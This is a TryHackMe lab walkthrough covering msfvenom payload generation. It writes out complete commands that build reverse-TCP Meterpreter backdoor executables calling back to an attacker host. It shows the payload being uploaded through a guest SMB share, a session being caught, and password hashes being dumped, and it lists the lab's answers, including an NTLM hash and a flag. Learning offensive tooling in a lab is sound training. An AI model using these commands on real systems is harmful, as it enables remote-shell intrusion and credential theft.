# TryHackMe- Metasploit: Payload Generation Walkthrough
Hello! A bit late for this week, but here we are…

## Task 1 Introduction

We are given an introduction to msfvenom, in general. Some important points to know and understand:

* Put simply, msfvenom generates payloads for you when msfconsole isn’t enough.
* What **msfvenom** is capable of:

_1 Generate standalone executables (.exe, .elf, .apk, .war) that deliver a Meterpreter session or command shell when executed on the target_

_2 Produce raw shellcode in languages like C, Python, PowerShell, or C# for embedding in your own tools_

_3 Create web shells (PHP, ASP, JSP) for upload through web application vulnerabilities_

_4 Encode payloads to remove bad characters or transform their byte patterns_

_5 Inject payloads into existing legitimate binaries to make them appear less suspicious_

* msfpayload and msfencode merged into msfvenom in 2015
* msfvenom adds a manual delivery step to your workflow

And of course, you need to be comfortable with the previous three rooms in the module. Without further ado, let’s dive straight in.

## Task 2 Basic Syntax and Listing Options
We learn about the basic structure of a msfvenom command, and some flags that we will use regularly. I strongly suggest reading it though twice as a beginner, so you gain an overview of the commands you will have to use.

There’s also some material based on the -l flag- listing payloads, output formats, encoders…(and piping the output into grep), and checking payload options.

_What flag sets the output format in msfvenom?_

**-f**

---

_What flag specifies the payload to generate?_

**-p**

## Task 3 Staged vs. Stageless Payloads

Recall what are staged and stageless payloads- how it works, when to use it, and most importantly, how to generate it with msfvenom. Also a brief mention of how the handlers behave differently.

_Which payload type is self-contained and does not require a second download: staged or stageless?_

**stageless**

## Task 4 Generating Payloads and Output Formats

We understand the difference between executable formats vs. transform formats, some common payload recipes and common format choices.

_What output format would you use to generate a Linux binary executable?_

**elf**

---

_Write the full msfvenom command to generate a stageless Windows x64 Meterpreter reverse TCP payload as an executable file named backdoor.exe, connecting back to 10.10.14.12 on port 5555._

**msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=10.10.14.12 LPORT=5555 -f exe -o backdoor.exe**

Explanation:

* `msfvenom`: the function

* `-p`: specifies the payload

* `windows/x64/meterpreter_reverse_tcp`: the payload

* `LHOST=10.10.14.12`: the local host ip
  
* `LPORT=5555`: the local port number
  
* `-f`: specifies format
  
* `exe`: the executable format for windows
  
* `-o`: specifies the output file
  
## Task 5 Encodes and Evasion Basics

The material addresses the persistent misconception in beginner penetration testing circles that encoding a payload with msfvenom will bypass antivirus software.

Important notes:

* An **encoder** transforms the payload’s byte sequence into a different representation.

_“The primary legitimate use cases for encoding are:
**Bad character removal**: Certain exploit delivery channels cannot tolerate specific byte values. For example, a buffer overflow exploited through a string copy function might break if the payload contains null bytes (`\x00`), newlines (`\x0a`), or carriage returns (`\x0d`). Encoding transforms the payload so these bytes never appear._

_**Format compliance**: Some delivery channels have character set restrictions (e.g., only printable ASCII). Encoding can ensure the payload fits within those constraints.”_

* _"The -e flag selects an encoder, -i sets the number of encoding iterations, and -b specifies bad characters to avoid”_
* Encoding can no longer bypass modern AV, but is still useful for **bad character avoidance in exploit development.**

_What is the name of the most well-known Metasploit encoder?_

**x86/shikata_ga_nai**

---

_What msfvenom flag specifies characters that must not appear in the payload output?_

**-b**

## Task 6 Payload Injection and Multi-Platform Platforms

_“But what if you want the payload to look like a legitimate application? And what about targets beyond Windows and Linux?”_

The solution, is to inject a payload into existing binaries. We learn about the -x flag and the -k flag, and the detection risks that template injection brings.

Read through the parts about multi-platform payloads and choosing the right platform and format.

_What msfvenom flag injects a payload into an existing executable template?_

**-x**

## Task 7 Handlers and Catching Shells

How to set up a handler once you’ve delivered the payload.

Look out for a **mismatch between the handler configuration and the payload that was generated**. (Trust me- this has caused a lot of mayhem personally)

Read through the **The Full Generate → Deliver → Catch Workflow** part in the reading material- the workflow is important in the following task.

The handler tips are useful as well.

_What Metasploit module is used as a universal listener for catching reverse shell connections?_

**exploit/multi/handler**

---

_What handler option should you set to false if you want the handler to keep listening after the first session is established?_

**ExitOnSession**

## Task 8 Capstone Challenge

Start the attack box and lab machine.

_Generate a Meterpreter payload in `.exe` format._

According to the hints and objectives sections, we generate a Windows Meterpreter payload in EXE format using `msfvenom`.

```
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=[Attackbox_IP] LPORT=443 -f exe -o bruh.exe
```

(Please don’t mind the name, it was simply ill humour)

* For `LPORT=443`: commonly allowed through outbound firewalls, and port 4444 doesn’t work
  
<img width="1400" height="340" alt="image" src="https://github.com/user-attachments/assets/da5e254e-735f-4d2d-bd4b-4a174b3a5a4c" />


---

_Transfer the payload to the target machine and catch a Meterpreter session on the target machine._

Now we have generated the payload, we start a handler to catch the connection.

We start msfconsole in a seperate terminal:

```
msfconsole
```

In the `msf>` prompt, we run the following command to select the module:

```
use exploit/multi/handler
```

Then:

```
set PAYLOAD windows/x64/meterpreter_reverse_tcp
```

to select the payload.

After that, we specify LHOST using:

```
set LHOST [Attackbox_IP]
```

Then LPORT:

```
set LPORT 443
```

Finally, we run

```
run
```

We see the following output after a couple of seconds:

```
[*] Started reverse TCP handler on [Attackbox_IP]:443
```

With the handler listening, we upload the file.

In another terminal tab, I ran

```
msfconsole
```

followed by

```
use auxiliary/admin/smb/upload_file
```

to select the module.

Then we set RHOSTS:

```
set RHOSTS [LAB_MACHINE_IP]
```

And SMBUser, followed by the SMBShare value:

```
set SMBUser guest
```

```
set SMBShare public
```

Then we set LPATH and RPATH:

```
set LPATH /root/bruh.exe
```

```
set RPATH bruh.exe
```

Finally, run

```
exploit
```

You should see a similar output:

<img width="1240" height="180" alt="image" src="https://github.com/user-attachments/assets/17d9466b-9944-49c1-a5d4-dc52837d1d03" />

Going back to the terminal that we set the handler on: we successfully captured the meterpreter session!

<img width="1400" height="165" alt="image" src="https://github.com/user-attachments/assets/b396fbb2-3696-4561-a7d4-8bc8fa83af2d" />

For me, my `msfconsole>` prompt did not return. I had to press ctrl+c to return to the

<img width="566" height="32" alt="image" src="https://github.com/user-attachments/assets/13cc4ceb-179e-45f4-b0d1-89a2b5b7f58b" />

prompt and run:

```
sessions -l
```

to list active sessions.

<img width="1400" height="383" alt="image" src="https://github.com/user-attachments/assets/9fab416d-c5cc-49f4-9d8a-2098d9534ad7" />

After you make sure the id of the session, interact with it using:

```
sessions -i 1
```

---

_Use a post-exploitation module to dump the password hashes of other users on the system. What is jim’s NTLM hash?_


In the `meterpreter>` prompt, run

```
hashdump
```

to dump the password hashes.

<img width="1400" height="549" alt="image" src="https://github.com/user-attachments/assets/7a568b1b-8804-40d9-9bd6-4abe51ebec69" />

**1e3fe826df1e5af582a98c034cafa9f4**

---

_Find the flag somewhere in C:\Users\Administrator. What's its value?_

First, we use the search command:

```
search -f flag.txt -d C:/Users/Administrator
```

* `-f` specifies the file
  
* `-d` specifies the directory
  
<img width="1400" height="339" alt="image" src="https://github.com/user-attachments/assets/83516545-10f5-4786-9ffc-3531611f98ae" />

We have found the directory of flag.txt.

To view the contents:

```
cat 'C:\Users\Administrator\Documents\flag.txt'
```

* remember the quotes!

<img width="1264" height="106" alt="image" src="https://github.com/user-attachments/assets/23445dcc-c3d6-44a5-a2be-d96e2baac0b1" />

**THM{capst0ne_pwn3d_v1a_writable_share}**

---

Another room done! Again that’s all for this week, thank you for reading till the end. If you found this walkthrough helpful please leave a star to support me!
